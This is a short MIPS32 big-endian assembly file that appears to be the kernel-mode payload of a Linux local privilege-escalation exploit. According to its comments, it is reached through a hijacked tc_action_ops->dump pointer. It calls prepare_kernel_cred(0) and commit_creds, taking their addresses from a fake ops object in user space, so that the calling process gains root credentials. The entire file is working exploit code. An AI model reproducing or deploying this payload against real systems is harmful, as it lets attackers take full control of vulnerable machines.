# SPDX-License-Identifier: AGPL-3.0-or-later
/*
 * Runs in kernel mode (called through a fake tc_action_ops->dump).
 * MIPS32r1, o32, big endian.
 *
 * $28 is the kernel thread_info pointer; it must not be touched.
 * The function addresses are read from the user-space fake ops object,
 * which the kernel has already dereferenced to reach this code.
 */
    .text
    .globl kernel_payload
    .ent kernel_payload
    .set noreorder
kernel_payload:
    addiu   $sp, $sp, -32
    sw      $ra, 28($sp)
    sw      $s0, 24($sp)

    lui     $t9, %hi(ops)
    addiu   $t9, $t9, %lo(ops)
    lw      $t9, 36($t9)            /* ops.act = prepare_kernel_cred */
    move    $a0, $zero
    jalr    $t9
    nop
    beqz    $v0, 2f
    nop

    move    $a0, $v0
    lui     $t9, %hi(ops)
    addiu   $t9, $t9, %lo(ops)
    lw      $t9, 44($t9)            /* ops.cleanup = commit_creds */
    jalr    $t9
    nop

2:
    lw      $ra, 28($sp)
    lw      $s0, 24($sp)
    addiu   $sp, $sp, 32
    move    $v0, $zero
    jr      $ra
    nop
    .set reorder
    .end kernel_payload
